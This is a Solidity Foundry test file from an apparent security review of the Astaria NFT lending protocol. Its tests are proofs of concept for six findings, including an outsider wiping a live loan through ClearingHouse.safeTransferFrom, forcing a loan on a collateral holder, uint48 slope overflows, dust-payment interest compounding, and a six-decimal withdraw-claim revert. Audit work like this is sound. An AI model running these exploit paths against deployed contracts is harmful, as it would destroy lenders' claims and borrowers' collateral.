// SPDX-License-Identifier: BUSL-1.1
pragma solidity =0.8.17;

import "core/test/TestHelpers.t.sol";
import {MockERC20} from "solmate/test/utils/mocks/MockERC20.sol";

/// Reviewer A (value flows). Builds commitments in Solidity (single-leaf merkle tree, root == leaf,
/// empty proof) so no ffi is needed.
contract ReviewATest is TestHelpers {
  using CollateralLookup for address;
  using FixedPointMathLib for uint256;

  // ---------------------------------------------------------------- helpers
  function _terms(
    address vault,
    uint256 strategistPK,
    address tokenContract,
    uint256 tokenId,
    ILienToken.Details memory lienDetails,
    uint256 amount,
    ILienToken.Stack[] memory stack
  ) internal returns (IAstariaRouter.Commitment memory c) {
    bytes memory nlr = abi.encode(
      IUniqueValidator.Details({
        version: uint8(1),
        token: tokenContract,
        tokenId: tokenId,
        borrower: address(0),
        lien: lienDetails
      })
    );
    bytes32 root = keccak256(nlr);
    IAstariaRouter.StrategyDetailsParam memory sd = IAstariaRouter
      .StrategyDetailsParam({
        version: uint8(0),
        deadline: block.timestamp + 10 days,
        vault: vault
      });
    bytes32 digest = keccak256(
      VaultImplementation(vault).encodeStrategyData(sd, root)
    );
    (uint8 v, bytes32 r, bytes32 s) = vm.sign(strategistPK, digest);
    c = IAstariaRouter.Commitment({
      tokenContract: tokenContract,
      tokenId: tokenId,
      lienRequest: IAstariaRouter.NewLienRequest({
        strategy: sd,
        nlrDetails: nlr,
        merkle: IAstariaRouter.MerkleData({
          root: root,
          proof: new bytes32[](0)
        }),
        stack: stack,
        amount: amount,
        v: v,
        r: r,
        s: s
      })
    });
  }

  // borrower = msg.sender of commitToLiens; prank-friendly
  function _borrow(
    address who,
    address vault,
    address tokenContract,
    uint256 tokenId,
    ILienToken.Details memory d,
    uint256 amount,
    ILienToken.Stack[] memory stack
  ) internal returns (ILienToken.Stack[] memory newStack) {
    IAstariaRouter.Commitment[] memory cs = new IAstariaRouter.Commitment[](1);
    cs[0] = _terms(vault, strategistOnePK, tokenContract, tokenId, d, amount, stack);
    vm.startPrank(who);
    ERC721(tokenContract).setApprovalForAll(address(ASTARIA_ROUTER), true);
    COLLATERAL_TOKEN.setApprovalForAll(address(ASTARIA_ROUTER), true);
    (, newStack) = ASTARIA_ROUTER.commitToLiens(cs);
    vm.stopPrank();
  }

  function _publicVault() internal returns (address v) {
    v = _createPublicVault({
      strategist: strategistOne,
      delegate: strategistTwo,
      epochLength: 14 days
    });
  }

  // ------------------------------------------------------------------ A-01
  /// ClearingHouse.safeTransferFrom has no caller check. On a healthy, never-liquidated loan an
  /// outsider calls it with the vault asset as payment token and amount 0: the auction price is 0
  /// (no auction data), payDebtViaClearingHouse runs with an empty stack and deletes the lien state,
  /// and settleAuction burns the CollateralToken. The lender's claim becomes unpayable and
  /// unliquidatable, and the borrower's NFT is stuck in the ClearingHouse.
  function testA01_outsiderWipesLiveLoanViaClearingHouse() public {
    TestNFT nft = new TestNFT(1);
    address tokenContract = address(nft);
    uint256 tokenId = 0;
    address pv = _publicVault();
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pv);

    ILienToken.Stack[] memory stack = _borrow(
      address(this), pv, tokenContract, tokenId, standardLienDetails, 10 ether,
      new ILienToken.Stack[](0)
    );
    uint256 collateralId = tokenContract.computeId(tokenId);
    ClearingHouse ch = COLLATERAL_TOKEN.getClearingHouse(collateralId);
    assertTrue(LIEN_TOKEN.getCollateralState(collateralId) != bytes32(0));

    address attacker = address(0xBAD);
    vm.prank(attacker);
    ch.safeTransferFrom(attacker, attacker, uint256(uint160(address(WETH9))), 0, "");

    // lien state erased, CollateralToken burned, NFT stuck in the ClearingHouse
    assertEq(LIEN_TOKEN.getCollateralState(collateralId), bytes32(0));
    vm.expectRevert();
    COLLATERAL_TOKEN.ownerOf(collateralId);
    assertEq(nft.ownerOf(tokenId), address(ch));
    // the lien token still exists, owned by the vault, but cannot be repaid ...
    assertEq(LIEN_TOKEN.ownerOf(stack[0].point.lienId), pv);
    vm.deal(address(this), 20 ether);
    WETH9.deposit{value: 20 ether}();
    WETH9.approve(address(TRANSFER_PROXY), type(uint256).max);
    vm.expectRevert(
      abi.encodeWithSelector(
        ILienToken.InvalidState.selector,
        ILienToken.InvalidStates.EMPTY_STATE
      )
    );
    LIEN_TOKEN.makePayment(collateralId, stack, 0, 10 ether);
    // ... nor liquidated after expiry
    vm.warp(stack[0].point.end + 1);
    vm.expectRevert();
    ASTARIA_ROUTER.liquidate(stack, 0);
    // the vault still books the 10 ether principal plus interest as an asset
    assertGt(PublicVault(pv).totalAssets(), 50 ether);
  }

  // ------------------------------------------------------------------ A-02
  /// A PublicVault that buys out a lien (VaultImplementation.buyoutLien) never runs _afterCommitToLien:
  /// its slope and liensOpenForEpoch are not increased. A later partial payment on that lien
  /// subtracts the lien slope from a zero slope in an unchecked block: slope wraps to ~2^48 and
  /// totalAssets explodes.
  function testA02_buyoutByPublicVault_partialPaymentWrapsSlope() public {
    TestNFT nft = new TestNFT(1);
    address tokenContract = address(nft);
    uint256 tokenId = 0;
    address pvA = _publicVault();
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pvA);
    ILienToken.Stack[] memory stack = _borrow(
      address(this), pvA, tokenContract, tokenId, standardLienDetails, 10 ether,
      new ILienToken.Stack[](0)
    );
    vm.warp(block.timestamp + 3 days);

    address pvB = _publicVault();
    _lendToVault(Lender({addr: address(2), amountToLend: 50 ether}), pvB);
    IAstariaRouter.Commitment memory refi = _terms(
      pvB, strategistOnePK, tokenContract, tokenId, refinanceLienDetails, 10 ether, stack
    );
    (ILienToken.Stack[] memory newStack, ) = VaultImplementation(pvB).buyoutLien(
      stack, uint8(0), refi
    );
    assertEq(LIEN_TOKEN.ownerOf(newStack[0].point.lienId), pvB);
    assertEq(PublicVault(pvB).getSlope(), 0, "buyer slope not updated");
    uint256 before = PublicVault(pvB).totalAssets();

    // anyone makes a small payment on the bought-out lien
    vm.warp(block.timestamp + 1 days);
    _pay(newStack, 0, 1 ether, address(0xCAFE));
    assertGt(PublicVault(pvB).getSlope(), 2**47, "slope wrapped");
    // true interest on a ~10 ether lien for a day is ~0.04 ether; the vault now books ~24 ether/day
    vm.warp(block.timestamp + 1 days);
    assertGt(PublicVault(pvB).totalAssets(), before + 10 ether);
  }

  /// Same root cause: full repayment of the bought-out lien reverts (liensOpenForEpoch underflows),
  /// so the borrower cannot repay and is pushed into liquidation.
  function testA02b_buyoutByPublicVault_fullRepaymentReverts() public {
    TestNFT nft = new TestNFT(1);
    address tokenContract = address(nft);
    uint256 tokenId = 0;
    address pvA = _publicVault();
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pvA);
    ILienToken.Stack[] memory stack = _borrow(
      address(this), pvA, tokenContract, tokenId, standardLienDetails, 10 ether,
      new ILienToken.Stack[](0)
    );
    vm.warp(block.timestamp + 3 days);
    address pvB = _publicVault();
    _lendToVault(Lender({addr: address(2), amountToLend: 50 ether}), pvB);
    IAstariaRouter.Commitment memory refi = _terms(
      pvB, strategistOnePK, tokenContract, tokenId, refinanceLienDetails, 10 ether, stack
    );
    (ILienToken.Stack[] memory newStack, ) = VaultImplementation(pvB).buyoutLien(
      stack, uint8(0), refi
    );
    vm.warp(block.timestamp + 1 days);
    address payer = address(0xCAFE);
    vm.deal(payer, 30 ether);
    vm.startPrank(payer);
    WETH9.deposit{value: 30 ether}();
    WETH9.approve(address(TRANSFER_PROXY), 30 ether);
    vm.expectRevert(stdError.arithmeticError);
    LIEN_TOKEN.makePayment(newStack[0].lien.collateralId, newStack, 0, 30 ether);
    vm.stopPrank();
  }

  // ------------------------------------------------------------------ A-03
  /// VaultImplementation.commitToLien is callable by anyone, and _validateCommitment passes when
  /// receiver == holder. An outsider uses a strategist's published commitment to open a loan
  /// against a CollateralToken holder who never asked for it: the holder now owes principal +
  /// interest on the full amount, received the amount minus the protocol fee, and the NFT is locked
  /// until repaid or liquidated.
  function testA03_outsiderForcesLoanOnCollateralHolder() public {
    // turn the protocol fee on (normal configuration) to show the holder loses value immediately
    IAstariaRouter.File[] memory f = new IAstariaRouter.File[](2);
    f[0] = IAstariaRouter.File(IAstariaRouter.FileType.FeeTo, abi.encode(address(0xFEE)));
    f[1] = IAstariaRouter.File(
      IAstariaRouter.FileType.ProtocolFee, abi.encode(uint256(1), uint256(100))
    );
    ASTARIA_ROUTER.fileBatch(f);

    TestNFT nft = new TestNFT(0);
    address tokenContract = address(nft);
    uint256 tokenId = 7;
    address alice = address(0xA11CE);
    nft.mint(alice, tokenId);
    vm.prank(alice);
    nft.safeTransferFrom(alice, address(COLLATERAL_TOKEN), tokenId, "");
    uint256 collateralId = tokenContract.computeId(tokenId);
    assertEq(COLLATERAL_TOKEN.ownerOf(collateralId), alice);
    assertEq(LIEN_TOKEN.getCollateralState(collateralId), bytes32(0));

    address pv = _publicVault();
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pv);
    IAstariaRouter.Commitment memory c = _terms(
      pv, strategistOnePK, tokenContract, tokenId, standardLienDetails, 10 ether,
      new ILienToken.Stack[](0)
    );

    address attacker = address(0xBAD);
    vm.prank(attacker);
    (, ILienToken.Stack[] memory stack, uint256 payout) = VaultImplementation(pv)
      .commitToLien(c, alice);

    assertTrue(LIEN_TOKEN.getCollateralState(collateralId) != bytes32(0));
    assertEq(WETH9.balanceOf(alice), payout);
    assertEq(payout, 9.9 ether);
    // alice owes more than she received the moment the loan exists
    assertGt(LIEN_TOKEN.getOwed(stack[0]), payout);
    // and she cannot withdraw her NFT
    vm.prank(alice);
    vm.expectRevert();
    COLLATERAL_TOKEN.releaseToAddress(collateralId, alice);
  }

  // ------------------------------------------------------------------ A-04
  /// PublicVault.slope is uint48 and _afterCommitToLien adds each lien slope in an unchecked block.
  /// Each lien slope fits uint48 (safeCastTo48 passes) but the sum wraps: totalAssets drops and
  /// a depositor is minted shares at the wrong price.
  function testA04_slopeSumWrapsUint48() public {
    MockERC20 dai = new MockERC20("DAI", "DAI", 18);
    vm.startPrank(strategistOne);
    address pv = ASTARIA_ROUTER.newPublicVault(
      14 days, strategistTwo, address(dai), 0, false, new address[](0), 0
    );
    vm.stopPrank();
    dai.mint(address(1), 100_000 ether);
    vm.startPrank(address(1));
    dai.approve(pv, type(uint256).max);
    PublicVault(pv).deposit(100_000 ether, address(1));
    vm.stopPrank();

    // 200% APR (the router maximum), 2,000 DAI each: lien slope ~1.27e14 < 2^48 (~2.81e14)
    ILienToken.Details memory d = ILienToken.Details({
      maxAmount: 20_000 ether,
      rate: (uint256(1e16) * 200) / (365 days),
      duration: 10 days,
      maxPotentialDebt: 0,
      liquidationInitialAsk: 50_000 ether
    });
    TestNFT nft = new TestNFT(4);
    uint256 slopeSum;
    for (uint256 i; i < 3; i++) {
      ILienToken.Stack[] memory st = _borrow(
        address(this), pv, address(nft), i, d, 2_000 ether, new ILienToken.Stack[](0)
      );
      slopeSum += LIEN_TOKEN.calculateSlope(st[0]);
    }
    assertGt(slopeSum, type(uint48).max, "true slope exceeds uint48");
    assertEq(PublicVault(pv).getSlope(), slopeSum - (uint256(type(uint48).max) + 1), "slope wrapped");
    // after 5 days the vault books far less interest than accrued: totalAssets understated
    vm.warp(block.timestamp + 5 days);
    uint256 trueAssets = PublicVault(pv).getYIntercept() +
      slopeSum * (5 days);
    assertLt(PublicVault(pv).totalAssets() + 100 ether, trueAssets);
  }

  /// Same root cause, other face: a single 5,000-token lien at the router's maximum rate has a
  /// slope above uint48 and every such loan reverts in safeCastTo48 (18-decimal stablecoin vault).
  function testA04b_singleModestLienRevertsOnUint48Slope() public {
    MockERC20 dai = new MockERC20("DAI", "DAI", 18);
    vm.startPrank(strategistOne);
    address pv = ASTARIA_ROUTER.newPublicVault(
      14 days, strategistTwo, address(dai), 0, false, new address[](0), 0
    );
    vm.stopPrank();
    dai.mint(address(1), 100_000 ether);
    vm.startPrank(address(1));
    dai.approve(pv, type(uint256).max);
    PublicVault(pv).deposit(100_000 ether, address(1));
    vm.stopPrank();
    ILienToken.Details memory d = ILienToken.Details({
      maxAmount: 20_000 ether,
      rate: (uint256(1e16) * 200) / (365 days),
      duration: 10 days,
      maxPotentialDebt: 0,
      liquidationInitialAsk: 50_000 ether
    });
    TestNFT nft = new TestNFT(1);
    IAstariaRouter.Commitment[] memory cs = new IAstariaRouter.Commitment[](1);
    cs[0] = _terms(pv, strategistOnePK, address(nft), 0, d, 5_000 ether, new ILienToken.Stack[](0));
    nft.setApprovalForAll(address(ASTARIA_ROUTER), true);
    COLLATERAL_TOKEN.setApprovalForAll(address(ASTARIA_ROUTER), true);
    vm.expectRevert();
    ASTARIA_ROUTER.commitToLiens(cs);
  }

  // ------------------------------------------------------------------ A-05
  /// makePayment is permissionless and every payment capitalises accrued interest into
  /// point.amount (stack.point.amount = owed). A third party paying 1 wei daily turns the agreed
  /// simple interest into compound interest: the borrower owes more at the same time.
  function testA05_dustPaymentsCompoundBorrowerInterest() public {
    TestNFT nft = new TestNFT(1);
    address tokenContract = address(nft);
    address pv = _publicVault();
    _lendToVault(Lender({addr: address(1), amountToLend: 50 ether}), pv);
    ILienToken.Details memory d = standardLienDetails;
    d.rate = (uint256(1e16) * 200) / (365 days);
    ILienToken.Stack[] memory stack = _borrow(
      address(this), pv, tokenContract, 0, d, 10 ether, new ILienToken.Stack[](0)
    );
    uint256 endT = stack[0].point.end - 1;
    uint256 simpleOwed = LIEN_TOKEN.getOwed(stack[0], endT);

    address griefer = address(0xD057);
    vm.deal(griefer, 1 ether);
    vm.startPrank(griefer);
    WETH9.deposit{value: 1 ether}();
    WETH9.approve(address(TRANSFER_PROXY), type(uint256).max);
    vm.stopPrank();
    for (uint256 i; i < 9; i++) {
      vm.warp(block.timestamp + 1 days);
      vm.prank(griefer);
      stack = LIEN_TOKEN.makePayment(stack[0].lien.collateralId, stack, 0, 1);
    }
    uint256 compOwed = LIEN_TOKEN.getOwed(stack[0], endT);
    emit log_named_uint("simple owed", simpleOwed);
    emit log_named_uint("after dust payments", compOwed + 9);
    assertGt(compOwed + 9, simpleOwed + 0.01 ether);
  }

  // ------------------------------------------------------------------ A-06
  /// WithdrawProxy.claim computes transferAmount = withdrawRatio(1e18 scale) * balance / 10**decimals.
  /// For a 6-decimal asset this is 1e12 times too large; balance -= transferAmount underflows in an
  /// unchecked block and the transfer reverts. claim() (and every later processEpoch, which calls
  /// it) reverts for good, and the withdrawing LP's redeem is blocked by onlyWhenNoActiveAuction.
  MockERC20 internal a6usdc;
  address internal a6pv;
  uint256 internal a6u;
  address internal constant LP1 = address(0x1111);
  address internal constant LP2 = address(0x2222);

  function _a6deposit(address lp) internal {
    a6usdc.mint(lp, 10_000 * a6u);
    vm.startPrank(lp);
    a6usdc.approve(a6pv, type(uint256).max);
    PublicVault(a6pv).deposit(10_000 * a6u, lp);
    vm.stopPrank();
  }

  function _a6setupAndLiquidate(uint8 dec) internal returns (WithdrawProxy wp, uint256 collateralId) {
    a6u = 10**dec;
    a6usdc = new MockERC20("USDC", "USDC", dec);
    vm.startPrank(strategistOne);
    a6pv = ASTARIA_ROUTER.newPublicVault(
      14 days, strategistTwo, address(a6usdc), 0, false, new address[](0), 0
    );
    vm.stopPrank();
    _a6deposit(LP1);
    _a6deposit(LP2);

    ILienToken.Details memory d = ILienToken.Details({
      maxAmount: 5_000 * a6u,
      rate: (uint256(1e16) * 150) / (365 days),
      duration: 13 days,
      maxPotentialDebt: 0,
      liquidationInitialAsk: 2_000 * a6u
    });
    TestNFT nft = new TestNFT(1);
    ILienToken.Stack[] memory stack = _borrow(
      address(this), a6pv, address(nft), 0, d, 1_000 * a6u, new ILienToken.Stack[](0)
    );
    collateralId = address(nft).computeId(0);

    // LP1 signals withdrawal for the current epoch
    uint256 lp1Shares = PublicVault(a6pv).balanceOf(LP1);
    vm.prank(LP1);
    PublicVault(a6pv).redeemFutureEpoch(lp1Shares, LP1, LP1, 0);
    wp = PublicVault(a6pv).getWithdrawProxy(0);

    // loan expires one day before the epoch boundary and is liquidated
    vm.warp(stack[0].point.end);
    vm.prank(address(0x11D));
    ASTARIA_ROUTER.liquidate(stack, 0);
  }

  function _a6toClaim(uint8 dec) internal returns (WithdrawProxy wp) {
    uint256 collateralId;
    (wp, collateralId) = _a6setupAndLiquidate(dec);
    assertGt(wp.getFinalAuctionEnd(), 0);

    _warpToEpochEnd(a6pv);
    PublicVault(a6pv).processEpoch();
    assertGt(wp.getWithdrawRatio(), 0);

    // a buyer settles the auction (same ClearingHouse entry point Seaport uses for the consideration)
    ClearingHouse ch = COLLATERAL_TOKEN.getClearingHouse(collateralId);
    a6usdc.mint(address(ch), 1_900 * a6u);
    vm.prank(address(0xB1D));
    ch.safeTransferFrom(address(0xB1D), address(0xB1D), uint256(uint160(address(a6usdc))), 0, "");
    assertGt(a6usdc.balanceOf(address(wp)), 1_000 * a6u, "proxy received auction proceeds");

    vm.warp(wp.getFinalAuctionEnd() + 1);
    PublicVault(a6pv).transferWithdrawReserve();
  }

  /// control: the same flow with an 18-decimal asset claims fine
  function testA06_control18Decimals() public {
    WithdrawProxy wp = _a6toClaim(18);
    wp.claim();
    assertEq(wp.getFinalAuctionEnd(), 0);
  }

  function testA06_withdrawProxyClaimRevertsForSixDecimalAsset() public {
    WithdrawProxy wp = _a6toClaim(6);
    vm.expectRevert(bytes("TRANSFER_FAILED"));
    wp.claim();

    // LP1 cannot redeem: the proxy still waits for a claim that can never succeed
    uint256 wpShares = wp.balanceOf(LP1);
    vm.prank(LP1);
    vm.expectRevert();
    wp.redeem(wpShares, LP1, LP1);
  }
}

